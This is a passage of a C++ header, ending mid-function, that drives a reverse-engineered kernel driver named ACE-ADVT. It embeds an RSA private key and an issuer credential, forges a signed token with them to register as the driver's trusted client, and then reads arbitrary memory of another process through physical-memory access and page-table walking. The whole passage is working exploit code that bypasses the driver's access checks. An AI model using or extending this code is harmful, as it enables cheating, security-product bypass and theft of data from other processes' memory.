#pragma once

#ifndef NOMINMAX
#define NOMINMAX
#endif
#define WIN32_NO_STATUS
#include <Windows.h>
#undef WIN32_NO_STATUS
#include <ntstatus.h>
#include <winternl.h>
#include <bcrypt.h>
#include "PageTableWalker.hpp"

#include <algorithm>
#include <array>
#include <cstddef>
#include <cstdint>
#include <cstring>
#include <limits>
#include <string_view>
#include <vector>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "bcrypt.lib")

// ADVT_IDENTITY_BEGIN
namespace AdvtIdentity {

inline constexpr std::array<uint8_t, 848> IssuerCredential = {
    0x48, 0x41, 0x53, 0x52, 0x00, 0x00, 0x01, 0x00, 0x20, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00,
    0x20, 0x01, 0x00, 0x00, 0x30, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x5F, 0xA4, 0x09, 0x7C, 0xF9, 0x0C, 0xA6, 0xCE, 0xE5, 0x73, 0xAF, 0x65, 0xE0, 0xF1, 0x46, 0xB9,
    0x4A, 0x34, 0xA4, 0x23, 0x3F, 0x04, 0xDC, 0x09, 0x66, 0x5F, 0xE7, 0x97, 0x7A, 0x05, 0x25, 0xE3,
    0x89, 0x91, 0x33, 0xB4, 0x2F, 0xF7, 0xE3, 0xF1, 0x84, 0x0B, 0xB5, 0x25, 0x9E, 0xA4, 0xCD, 0xFF,
    0x08, 0x0D, 0xE8, 0xB9, 0xC9, 0xE8, 0x0D, 0x60, 0xCB, 0xB7, 0xD0, 0xAE, 0x73, 0xF5, 0x9A, 0xDB,
    0x15, 0xF6, 0xB7, 0x7E, 0x72, 0x48, 0xED, 0x1C, 0xE7, 0x11, 0xCA, 0x0C, 0x91, 0xCE, 0x91, 0x84,
    0x5A, 0xA3, 0x6C, 0xD1, 0x2A, 0xE9, 0x22, 0xA2, 0x91, 0x22, 0xEA, 0xC3, 0xF4, 0xED, 0x75, 0xAD,
    0x57, 0x10, 0xF9, 0x77, 0xF3, 0xC4, 0xBA, 0x11, 0x98, 0xB8, 0x58, 0xAB, 0xE4, 0xA7, 0x0D, 0xED,
    0x9F, 0xE3, 0x39, 0x0E, 0x61, 0x26, 0x10, 0x52, 0x1D, 0xBB, 0x60, 0x7E, 0xA7, 0x74, 0x04, 0x62,
    0x24, 0x3C, 0xCB, 0x34, 0x95, 0x6A, 0x50, 0xB6, 0xE7, 0x7D, 0x24, 0x5B, 0x6F, 0x83, 0x81, 0xEE,
    0x22, 0x54, 0x36, 0xE0, 0xE6, 0x72, 0x69, 0xA5, 0x0B, 0x2E, 0xDB, 0xE9, 0xFE, 0x54, 0x30, 0x61,
    0xB7, 0x83, 0xE2, 0xB4, 0xBB, 0xDD, 0x0B, 0xC0, 0x38, 0x44, 0xE8, 0x50, 0x62, 0x64, 0x53, 0xE9,
    0xFC, 0xFA, 0xE5, 0x9B, 0x23, 0x9A, 0x06, 0x17, 0x68, 0x90, 0x71, 0xBB, 0x67, 0x4E, 0x02, 0x2B,
    0xBD, 0xAC, 0x7D, 0xFF, 0xD1, 0x3A, 0x9E, 0x45, 0x06, 0xE1, 0x9C, 0xF5, 0x7D, 0x0C, 0xB6, 0x76,
    0x92, 0x34, 0x3F, 0xCC, 0xB3, 0xEA, 0x57, 0x07, 0x2A, 0x3C, 0x17, 0xC2, 0x6F, 0x09, 0x7C, 0x41,
    0x82, 0xD4, 0xF4, 0x44, 0x1E, 0x2E, 0x25, 0x54, 0xD2, 0xC1, 0x7F, 0xCD, 0xE5, 0x46, 0xB6, 0x20,
    0x51, 0x20, 0x57, 0x5D, 0x28, 0x9C, 0x28, 0xD4, 0x1A, 0xAD, 0x6E, 0xAB, 0x5E, 0x4D, 0x8F, 0x12,
    0x41, 0x45, 0x43, 0x41, 0x00, 0x00, 0x01, 0x00, 0x01, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x69, 0xF1, 0xC2, 0xE2, 0xE7, 0x04, 0xDC, 0x01, 0x69, 0xB1, 0x89, 0x5B, 0xB9, 0x23, 0xDD, 0x01,
    0x0B, 0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0xAC, 0xA8, 0x2A, 0x51, 0xCB, 0x12, 0x17, 0x1C,
    0x91, 0x96, 0x1D, 0x90, 0x1B, 0x51, 0x01, 0x44, 0xAE, 0xEA, 0x60, 0xA9, 0x39, 0x8F, 0xBD, 0x61,
    0x3B, 0x9F, 0xBB, 0x6A, 0xBC, 0xE7, 0xA3, 0x49, 0x9D, 0xD4, 0x9F, 0xD3, 0xBF, 0x1E, 0xAB, 0xC0,
    0xAA, 0x92, 0x3C, 0x4A, 0x87, 0x52, 0xB7, 0xB5, 0x30, 0xFD, 0xD3, 0x1C, 0xA5, 0x67, 0x86, 0xE9,
    0x34, 0xDB, 0x85, 0x54, 0x3E, 0xAE, 0x38, 0x63, 0x60, 0x3F, 0xA2, 0xE8, 0xDE, 0x6A, 0xF8, 0xF8,
    0x4E, 0x16, 0xC1, 0x39, 0x0F, 0x3E, 0x71, 0x02, 0x34, 0x78, 0x9E, 0xCE, 0x80, 0x77, 0x96, 0x16,
    0xCB, 0xA5, 0x08, 0xEE, 0xEA, 0x09, 0x1C, 0xCE, 0x8F, 0xE7, 0x0F, 0x55, 0xC8, 0xCD, 0xD5, 0xE1,
    0x22, 0x20, 0x4D, 0xAB, 0x70, 0xBD, 0x7F, 0x7E, 0x71, 0x9A, 0xA3, 0x4F, 0xAC, 0xE5, 0x68, 0x1E,
    0x9C, 0x63, 0x1F, 0x97, 0x33, 0x29, 0x99, 0xC1, 0x1D, 0x02, 0xDD, 0x07, 0x7C, 0xB3, 0xAF, 0x46,
    0xDB, 0x63, 0xCA, 0xB8, 0x1F, 0xC7, 0x94, 0xA9, 0x9C, 0x98, 0xEA, 0x25, 0xC1, 0xC8, 0x9F, 0x91,
    0x6A, 0x5B, 0xED, 0xAA, 0x4A, 0x8C, 0x22, 0xB9, 0x84, 0xF8, 0xB9, 0x72, 0x90, 0xB1, 0xD7, 0x5C,
    0xC4, 0x75, 0x20, 0x44, 0xCF, 0x13, 0xF9, 0x43, 0x52, 0x16, 0xB0, 0x1E, 0x8F, 0xDD, 0x5E, 0xF5,
    0x16, 0xFE, 0x2A, 0xC2, 0xF8, 0xE8, 0xF3, 0x44, 0x7E, 0x11, 0x3B, 0x44, 0xBF, 0x5C, 0x18, 0xD8,
    0xA0, 0xED, 0xE1, 0xA8, 0x43, 0x5B, 0x7A, 0xB3, 0x69, 0x48, 0x8A, 0xE9, 0xBF, 0x9C, 0x30, 0x01,
    0xA6, 0x40, 0x0F, 0x22, 0x5F, 0x54, 0x78, 0x05, 0x49, 0x11, 0x06, 0x6E, 0x0C, 0x67, 0x64, 0xD8,
    0x7A, 0xCF, 0x21, 0x8F, 0xB7, 0x8B, 0x65, 0x34, 0x27, 0x79, 0x93, 0x16, 0x16, 0xF6, 0x41, 0x36,
    0xCD, 0x67, 0xD7, 0xF7, 0x23, 0xC7, 0x06, 0xD7, 0x03, 0x00, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

inline constexpr std::array<uint8_t, 256> Modulus = {
    0xAC, 0xA8, 0x2A, 0x51, 0xCB, 0x12, 0x17, 0x1C, 0x91, 0x96, 0x1D, 0x90, 0x1B, 0x51, 0x01, 0x44,
    0xAE, 0xEA, 0x60, 0xA9, 0x39, 0x8F, 0xBD, 0x61, 0x3B, 0x9F, 0xBB, 0x6A, 0xBC, 0xE7, 0xA3, 0x49,
    0x9D, 0xD4, 0x9F, 0xD3, 0xBF, 0x1E, 0xAB, 0xC0, 0xAA, 0x92, 0x3C, 0x4A, 0x87, 0x52, 0xB7, 0xB5,
    0x30, 0xFD, 0xD3, 0x1C, 0xA5, 0x67, 0x86, 0xE9, 0x34, 0xDB, 0x85, 0x54, 0x3E, 0xAE, 0x38, 0x63,
    0x60, 0x3F, 0xA2, 0xE8, 0xDE, 0x6A, 0xF8, 0xF8, 0x4E, 0x16, 0xC1, 0x39, 0x0F, 0x3E, 0x71, 0x02,
    0x34, 0x78, 0x9E, 0xCE, 0x80, 0x77, 0x96, 0x16, 0xCB, 0xA5, 0x08, 0xEE, 0xEA, 0x09, 0x1C, 0xCE,
    0x8F, 0xE7, 0x0F, 0x55, 0xC8, 0xCD, 0xD5, 0xE1, 0x22, 0x20, 0x4D, 0xAB, 0x70, 0xBD, 0x7F, 0x7E,
    0x71, 0x9A, 0xA3, 0x4F, 0xAC, 0xE5, 0x68, 0x1E, 0x9C, 0x63, 0x1F, 0x97, 0x33, 0x29, 0x99, 0xC1,
    0x1D, 0x02, 0xDD, 0x07, 0x7C, 0xB3, 0xAF, 0x46, 0xDB, 0x63, 0xCA, 0xB8, 0x1F, 0xC7, 0x94, 0xA9,
    0x9C, 0x98, 0xEA, 0x25, 0xC1, 0xC8, 0x9F, 0x91, 0x6A, 0x5B, 0xED, 0xAA, 0x4A, 0x8C, 0x22, 0xB9,
    0x84, 0xF8, 0xB9, 0x72, 0x90, 0xB1, 0xD7, 0x5C, 0xC4, 0x75, 0x20, 0x44, 0xCF, 0x13, 0xF9, 0x43,
    0x52, 0x16, 0xB0, 0x1E, 0x8F, 0xDD, 0x5E, 0xF5, 0x16, 0xFE, 0x2A, 0xC2, 0xF8, 0xE8, 0xF3, 0x44,
    0x7E, 0x11, 0x3B, 0x44, 0xBF, 0x5C, 0x18, 0xD8, 0xA0, 0xED, 0xE1, 0xA8, 0x43, 0x5B, 0x7A, 0xB3,
    0x69, 0x48, 0x8A, 0xE9, 0xBF, 0x9C, 0x30, 0x01, 0xA6, 0x40, 0x0F, 0x22, 0x5F, 0x54, 0x78, 0x05,
    0x49, 0x11, 0x06, 0x6E, 0x0C, 0x67, 0x64, 0xD8, 0x7A, 0xCF, 0x21, 0x8F, 0xB7, 0x8B, 0x65, 0x34,
    0x27, 0x79, 0x93, 0x16, 0x16, 0xF6, 0x41, 0x36, 0xCD, 0x67, 0xD7, 0xF7, 0x23, 0xC7, 0x06, 0xD7
};

inline constexpr std::array<uint8_t, 128> Prime1 = {
    0xDC, 0xB9, 0x46, 0x67, 0x11, 0xC1, 0xCB, 0x21, 0x44, 0x86, 0xEB, 0x35, 0x8B, 0x22, 0xAF, 0x5D,
    0x10, 0xE9, 0xF0, 0xD4, 0x55, 0xDC, 0xFD, 0xF7, 0xC3, 0x71, 0xF1, 0x6A, 0x9A, 0x0B, 0x95, 0x2D,
    0xE8, 0xAE, 0xF3, 0xCF, 0xD5, 0xDF, 0x2D, 0x52, 0xD4, 0x5F, 0x97, 0x02, 0x05, 0xEF, 0xE5, 0xFA,
    0xC0, 0xE9, 0xF9, 0x56, 0x6C, 0x7F, 0x54, 0x37, 0x45, 0xCF, 0xE2, 0x43, 0xC6, 0x7C, 0xF8, 0xDC,
    0xD7, 0x35, 0xC1, 0x52, 0xC0, 0x07, 0x3F, 0xA2, 0xBC, 0xE7, 0x65, 0x1C, 0x25, 0xA7, 0x40, 0x3D,
    0x3A, 0xA5, 0x80, 0xFA, 0xDA, 0xB0, 0x09, 0x31, 0x1F, 0x2F, 0xEA, 0x7E, 0xA7, 0xC8, 0x73, 0x62,
    0xAF, 0xC5, 0x8C, 0x73, 0xFE, 0xA9, 0xCB, 0x08, 0x56, 0x3E, 0x02, 0x6B, 0x60, 0xC5, 0xFE, 0xE7,
    0x05, 0x77, 0x9C, 0x84, 0x21, 0x95, 0x2D, 0x0D, 0x34, 0x51, 0x10, 0x4D, 0x0A, 0x6A, 0x0D, 0x77
};

inline constexpr std::array<uint8_t, 128> Prime2 = {
    0xC8, 0x40, 0x46, 0xBF, 0x61, 0x5D, 0x2D, 0x7F, 0xFF, 0x52, 0xDF, 0x2C, 0xBC, 0x73, 0x9F, 0x59,
    0x3B, 0xBD, 0xBC, 0xE9, 0xA8, 0xE1, 0x54, 0xAA, 0xBA, 0x67, 0x8A, 0x28, 0x78, 0x73, 0xDA, 0x5E,
    0x00, 0xF1, 0x67, 0x76, 0xAF, 0x0C, 0x24, 0x85, 0xC1, 0x3F, 0x4B, 0xF5, 0x3A, 0x3A, 0x75, 0x36,
    0xCF, 0x4F, 0xC5, 0xAE, 0x6E, 0x3D, 0xAB, 0x92, 0x21, 0x99, 0x6B, 0xF1, 0xB0, 0x67, 0xD4, 0x65,
    0x9D, 0x98, 0xAD, 0x94, 0x08, 0x5A, 0x10, 0xFC, 0x28, 0x26, 0x21, 0x90, 0xA6, 0xFD, 0x01, 0x78,
    0xD1, 0x43, 0x56, 0xBE, 0x10, 0x13, 0xF8, 0x80, 0xA2, 0x1C, 0x95, 0x55, 0x21, 0x0D, 0xC3, 0x90,
    0x33, 0x01, 0x33, 0x57, 0x09, 0x46, 0xDE, 0x83, 0x1E, 0xE8, 0x74, 0x46, 0xD3, 0xFC, 0x2D, 0x8B,
    0xDB, 0x88, 0xB1, 0xBE, 0xF3, 0xEB, 0xD5, 0x82, 0x4E, 0x66, 0x53, 0x14, 0x35, 0x97, 0xA9, 0xA1
};

inline constexpr std::array<uint8_t, 3> PublicExponent = { 0x01, 0x00, 0x01 };

} // namespace AdvtIdentity
// ADVT_IDENTITY_END

namespace AdvtToken {

inline bool success(NTSTATUS status) {
    return status >= 0;
}

inline void write32(std::uint8_t* output, std::size_t offset, std::uint32_t value) {
    std::memcpy(output + offset, &value, sizeof(value));
}

inline void write64(std::uint8_t* output, std::size_t offset, std::uint64_t value) {
    std::memcpy(output + offset, &value, sizeof(value));
}

inline std::uint8_t rotl(std::uint8_t value, unsigned shift) {
    shift &= 7;
    return static_cast<std::uint8_t>((value << shift) | (value >> ((8 - shift) & 7)));
}

inline std::uint8_t adjacent(std::uint8_t value) {
    return static_cast<std::uint8_t>(((value & 0x55) << 1) | ((value & 0xaa) >> 1));
}

inline std::uint8_t pairs(std::uint8_t value) {
    return static_cast<std::uint8_t>(((value & 0x33) << 2) | ((value >> 2) & 0x33));
}

inline void encode(std::vector<std::uint8_t>& body) {
    const std::uint8_t size = static_cast<std::uint8_t>(body.size());
    for (std::size_t index = 0; index < body.size(); ++index) {
        const std::uint8_t position = static_cast<std::uint8_t>(size * index);
        const std::uint8_t original = body[index];
        const std::uint8_t low = static_cast<std::uint8_t>(16u * original + 85u * position);
        const std::uint8_t high = static_cast<std::uint8_t>(original + (original >> 4) +
                                                             6u * position);
        std::uint8_t value = rotl(static_cast<std::uint8_t>(low + (high & 0x0f)), 4);
        value = pairs(value);
        value = rotl(static_cast<std::uint8_t>(adjacent(value) + 54u * position), position);
        value = adjacent(value);
        body[index] = static_cast<std::uint8_t>((value << 4) |
            (((value >> 4) + position + value) & 0x0f));
    }
}

inline NTSTATUS sign(const std::uint8_t* claim, std::size_t claimLength,
                     std::vector<std::uint8_t>& signature) {
    BCRYPT_ALG_HANDLE rsa = nullptr, sha1 = nullptr;
    BCRYPT_KEY_HANDLE key = nullptr;
    BCRYPT_HASH_HANDLE hash = nullptr;
    auto finish = [&](NTSTATUS status) {
        if (hash) BCryptDestroyHash(hash);
        if (key) BCryptDestroyKey(key);
        if (sha1) BCryptCloseAlgorithmProvider(sha1, 0);
        if (rsa) BCryptCloseAlgorithmProvider(rsa, 0);
        return status;
    };

    NTSTATUS status = BCryptOpenAlgorithmProvider(&rsa, BCRYPT_RSA_ALGORITHM, nullptr, 0);
    if (!success(status)) return finish(status);

    BCRYPT_RSAKEY_BLOB header{};
    header.Magic = BCRYPT_RSAPRIVATE_MAGIC;
    header.BitLength = static_cast<ULONG>(AdvtIdentity::Modulus.size() * 8);
    header.cbPublicExp = static_cast<ULONG>(AdvtIdentity::PublicExponent.size());
    header.cbModulus = static_cast<ULONG>(AdvtIdentity::Modulus.size());
    header.cbPrime1 = static_cast<ULONG>(AdvtIdentity::Prime1.size());
    header.cbPrime2 = static_cast<ULONG>(AdvtIdentity::Prime2.size());

    std::vector<std::uint8_t> blob(sizeof(header) + header.cbPublicExp + header.cbModulus +
                                   header.cbPrime1 + header.cbPrime2);
    std::size_t offset = 0;
    auto append = [&](const void* source, std::size_t length) {
        std::memcpy(blob.data() + offset, source, length);
        offset += length;
    };
    append(&header, sizeof(header));
    append(AdvtIdentity::PublicExponent.data(), AdvtIdentity::PublicExponent.size());
    append(AdvtIdentity::Modulus.data(), AdvtIdentity::Modulus.size());
    append(AdvtIdentity::Prime1.data(), AdvtIdentity::Prime1.size());
    append(AdvtIdentity::Prime2.data(), AdvtIdentity::Prime2.size());

    status = BCryptImportKeyPair(rsa, nullptr, BCRYPT_RSAPRIVATE_BLOB, &key,
        blob.data(), static_cast<ULONG>(blob.size()), 0);
    if (!success(status)) return finish(status);
    status = BCryptOpenAlgorithmProvider(&sha1, BCRYPT_SHA1_ALGORITHM, nullptr, 0);
    if (!success(status)) return finish(status);

    ULONG objectLength = 0, written = 0;
    status = BCryptGetProperty(sha1, BCRYPT_OBJECT_LENGTH,
        reinterpret_cast<PUCHAR>(&objectLength), sizeof(objectLength), &written, 0);
    if (!success(status)) return finish(status);
    std::vector<std::uint8_t> object(objectLength);
    status = BCryptCreateHash(sha1, &hash, object.data(), objectLength, nullptr, 0, 0);
    if (!success(status)) return finish(status);
    status = BCryptHashData(hash, const_cast<PUCHAR>(claim),
        static_cast<ULONG>(claimLength), 0);
    if (!success(status)) return finish(status);
    std::array<std::uint8_t, 20> digest{};
    status = BCryptFinishHash(hash, digest.data(), static_cast<ULONG>(digest.size()), 0);
    if (!success(status)) return finish(status);

    BCRYPT_PKCS1_PADDING_INFO padding{BCRYPT_SHA1_ALGORITHM};
    ULONG signatureLength = 0;
    status = BCryptSignHash(key, &padding, digest.data(), static_cast<ULONG>(digest.size()),
                            nullptr, 0, &signatureLength, BCRYPT_PAD_PKCS1);
    if (!success(status)) return finish(status);
    signature.resize(signatureLength);
    status = BCryptSignHash(key, &padding, digest.data(), static_cast<ULONG>(digest.size()),
        signature.data(), signatureLength, &signatureLength, BCRYPT_PAD_PKCS1);
    if (!success(status)) return finish(status);
    signature.resize(signatureLength);
    return finish(signature.size() == AdvtIdentity::Modulus.size()
        ? STATUS_SUCCESS : STATUS_DATA_ERROR);
}

inline NTSTATUS build(DWORD processId, std::vector<std::uint8_t>& body) {
    std::array<std::uint8_t, 32> claim{};
    write64(claim.data(), 0, processId);
    FILETIME time{};
    GetSystemTimeAsFileTime(&time);
    write64(claim.data(), 8, (static_cast<std::uint64_t>(time.dwHighDateTime) << 32) |
                              time.dwLowDateTime);
    write64(claim.data(), 16, 0x0000434F00000A32ull);
    write64(claim.data(), 24, 4097);

    std::vector<std::uint8_t> signature;
    NTSTATUS status = sign(claim.data(), claim.size(), signature);
    if (!success(status)) return status;

    std::vector<std::uint8_t> signedClaim(32 + signature.size() + claim.size(), 0);
    write64(signedClaim.data(), 0, 0x0001000052534148ull);
    write32(signedClaim.data(), 8, 32);
    write32(signedClaim.data(), 12, static_cast<std::uint32_t>(signature.size()));
    write32(signedClaim.data(), 16, static_cast<std::uint32_t>(32 + signature.size()));
    write32(signedClaim.data(), 20, static_cast<std::uint32_t>(claim.size()));
    std::memcpy(signedClaim.data() + 32, signature.data(), signature.size());
    std::memcpy(signedClaim.data() + 32 + signature.size(), claim.data(), claim.size());

    body.assign(24 + AdvtIdentity::IssuerCredential.size() + signedClaim.size(), 0);
    write64(body.data(), 0, 0x0001000041434541ull);
    write32(body.data(), 8, 24);
    write32(body.data(), 12, static_cast<std::uint32_t>(AdvtIdentity::IssuerCredential.size()));
    write32(body.data(), 16, static_cast<std::uint32_t>(24 +
                                                         AdvtIdentity::IssuerCredential.size()));
    write32(body.data(), 20, static_cast<std::uint32_t>(signedClaim.size()));
    std::memcpy(body.data() + 24, AdvtIdentity::IssuerCredential.data(),
                AdvtIdentity::IssuerCredential.size());
    std::memcpy(body.data() + 24 + AdvtIdentity::IssuerCredential.size(),
                signedClaim.data(), signedClaim.size());
    return STATUS_SUCCESS;
}

} // namespace AdvtToken

// ACE-ADVT.devirt.sys protocol. Evidence: analysis/ACE-ADVT/ACE-ADVT-IOCTL-protocol.md.
class ADVTController final {
public:
    enum class Cr3Method { ProcessContext, EprocessDirectoryTableBase };
    enum class PhysicalReadMethod { MmCopyMemory, PhysicalMemorySection };

    ADVTController() = default;

    ~ADVTController() { close(); }
    ADVTController(const ADVTController&) = delete;
    ADVTController& operator=(const ADVTController&) = delete;

    NTSTATUS connect() {
        close();
        WCHAR path[] = L"\\??\\Global\\ACE-ADVT";
        UNICODE_STRING name{static_cast<USHORT>(sizeof(path) - sizeof(WCHAR)),
                            static_cast<USHORT>(sizeof(path)), path};
        OBJECT_ATTRIBUTES attributes{};
        InitializeObjectAttributes(&attributes, &name, OBJ_CASE_INSENSITIVE, nullptr, nullptr);
        IO_STATUS_BLOCK io{};
        NTSTATUS status = NtOpenFile(&handle_, GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
            &attributes, &io, FILE_SHARE_READ | FILE_SHARE_WRITE, FILE_SYNCHRONOUS_IO_NONALERT);
        if (!NT_SUCCESS(status)) { handle_ = nullptr; return status; }
        return status;
    }

    NTSTATUS init(DWORD pid, PhysicalReadMethod readMethod, Cr3Method cr3Method) {
        if (!handle_) return STATUS_INVALID_HANDLE;
        cr3_ = 0;
        peb_ = 0;
        pid_ = 0;
        readMethod_ = PhysicalReadMethod::MmCopyMemory;
        if ((cr3Method != Cr3Method::ProcessContext &&
             cr3Method != Cr3Method::EprocessDirectoryTableBase) ||
            (readMethod != PhysicalReadMethod::MmCopyMemory &&
             readMethod != PhysicalReadMethod::PhysicalMemorySection))
            return STATUS_INVALID_PARAMETER;
        if (!registered_) {
            std::uint32_t driverResult = 0;
            NTSTATUS status = management(kInitializeClients, nullptr, 0, &driverResult);
            if (driverResult == 48) {
                status = management(kBootstrapDriver, nullptr, 0);
                if (!NT_SUCCESS(status)) return status;
                status = management(kInitializeClients, nullptr, 0);
            }
            if (!NT_SUCCESS(status)) return status;
            status = management(kInitializeTickets, nullptr, 0);
            if (!NT_SUCCESS(status)) return status;
            status = management(kEnableProcessNotifications, nullptr, 0);
            if (!NT_SUCCESS(status)) return status;
            std::array<std::uint8_t, 16> registration{};
            write32(registration.data(), 0, GetCurrentProcessId());
            write64(registration.data(), 8, 1);
            status = management(kRegisterClient, registration.data(), registration.size());
            if (!NT_SUCCESS(status)) return status;
            registered_ = true;
        }
        if (token_ == 0) {
            const NTSTATUS status = registerIdentity();
            if (!NT_SUCCESS(status)) return status;
        }
        pid_ = pid ? pid : GetCurrentProcessId();
        readMethod_ = readMethod;
        const NTSTATUS status = cr3Method == Cr3Method::ProcessContext
            ? refreshCr3() : listCr3();
        if (!NT_SUCCESS(status)) { cr3_ = 0; peb_ = 0; }
        return status;
    }

    void close() noexcept {
        cr3_ = 0;
        peb_ = 0;
        pid_ = 0;
        readMethod_ = PhysicalReadMethod::MmCopyMemory;
        registered_ = false;
        token_ = 0;
        if (handle_) {
            NtClose(handle_);
            handle_ = nullptr;
        }
    }

    std::uint64_t cr3() const noexcept { return cr3_; }

    NTSTATUS refreshCr3() {
        if (!handle_) return STATUS_INVALID_HANDLE;
        if (!registered_) return STATUS_DEVICE_NOT_READY;
        if (pid_ == 0) return STATUS_DEVICE_NOT_READY;
        ProcessRecord record{};
        const NTSTATUS status = query(pid_, record);
        if (!NT_SUCCESS(status)) return status;
        if (record.cr3 == 0) return STATUS_DATA_ERROR;
        cr3_ = record.cr3;
        peb_ = record.peb;
        return STATUS_SUCCESS;
    }

    NTSTATUS read(std::uint64_t address, void* output, std::size_t length) {
        if (!handle_) return STATUS_INVALID_HANDLE;
        if (!registered_) return STATUS_DEVICE_NOT_READY;
        if (cr3_ == 0) return STATUS_DEVICE_NOT_READY;
        NTSTATUS physicalStatus = STATUS_SUCCESS;
        auto reader = [this, &physicalStatus](std::uint64_t physicalAddress,
                                               void* destination, std::size_t count) {
            physicalStatus = physical(physicalAddress, destination, count);
            return NT_SUCCESS(physicalStatus);
        };
        std::size_t bytesRead = 0;
        PageTableWalker::Failure failure{};
        if (PageTableWalker::read(cr3_, address, output, length, reader, bytesRead, failure))
            return STATUS_SUCCESS;
        if (failure.error == PageTableWalker::Error::PhysicalReadFailed) return physicalStatus;
        if (failure.error == PageTableWalker::Error::InvalidArgument) return STATUS_INVALID_PARAMETER;
        return STATUS_INVALID_ADDRESS;
    }

    NTSTATUS moduleBase(const wchar_t* name, std::uint64_t& base) {
        std::wstring_view moduleName = name ? std::wstring_view(name) : std::wstring_view{};
        base = 0;
        if (!handle_) return STATUS_INVALID_HANDLE;
        if (!cr3_ || !userRange(peb_, 0x20)) return STATUS_DEVICE_NOT_READY;

        NTSTATUS status = STATUS_SUCCESS;
        if (moduleName.empty()) {
            std::uint64_t imageBase = 0;
            status = read(peb_ + 0x10, &imageBase, sizeof(imageBase));
            if (!NT_SUCCESS(status)) return status;
            if (!userRange(imageBase, 1)) return STATUS_DATA_ERROR;
            base = imageBase;
            return STATUS_SUCCESS;
        }

        if (moduleName.empty() || moduleName.size() > 2048) return STATUS_INVALID_PARAMETER;

        std::uint64_t ldr = 0;
        status = read(peb_ + 0x18, &ldr, sizeof(ldr));
        if (!NT_SUCCESS(status)) return status;
        if (!userRange(ldr, 0x20)) return STATUS_DATA_ERROR;
        const std::uint64_t head = ldr + 0x10;
        std::uint64_t current = 0;
        status = read(head, &current, sizeof(current));
        if (!NT_SUCCESS(status)) return status;

        std::uint64_t previous = head;
        for (unsigned index = 0; index < 1024; ++index) {
            if (current == head) return STATUS_NOT_FOUND;
            if (!userRange(current, 0x68)) return STATUS_DATA_ERROR;
            std::array<std::uint8_t, 0x68> entry{};
            status = read(current, entry.data(), entry.size());
            if (!NT_SUCCESS(status)) return status;
            const std::uint64_t next = read64(entry.data(), 0);
            if (read64(entry.data(), 8) != previous ||
                (next != head && !userRange(next, 0x68))) return STATUS_DATA_ERROR;
            std::uint16_t nameLength = 0, maximumLength = 0;
            std::memcpy(&nameLength, entry.data() + 0x58, sizeof(nameLength));
            std::memcpy(&maximumLength, entry.data() + 0x5a, sizeof(maximumLength));
            if (nameLength != 0) {
                if ((nameLength & 1) || nameLength > maximumLength || nameLength > 4096 ||
                    !userRange(read64(entry.data(), 0x60), nameLength)) return STATUS_DATA_ERROR;
                if (nameLength / sizeof(wchar_t) == moduleName.size()) {
                    std::vector<wchar_t> name(nameLength / sizeof(wchar_t) + 1, 0);
                    status = read(read64(entry.data(), 0x60), name.data(), nameLength);
                    if (!NT_SUCCESS(status)) return status;
                    if (_wcsnicmp(name.data(), moduleName.data(), moduleName.size()) == 0) {
                        const std::uint64_t dllBase = read64(entry.data(), 0x30);
                        if (!userRange(dllBase, 1) || read32(entry.data(), 0x40) == 0)
                            return STATUS_DATA_ERROR;
                        base = dllBase;
                        return STATUS_SUCCESS;
                    }
                }
            }
            previous = current;
            current = next;
        }
        return STATUS_DATA_ERROR;
    }

private:
    static bool userRange(std::uint64_t address, std::size_t size) noexcept {
        constexpr std::uint64_t last = 0x00007FFFFFFFFFFFull;
        return size != 0 && address >= 0x10000 && address <= last &&
            size - 1 <= last - address;
    }

    NTSTATUS listCr3() {
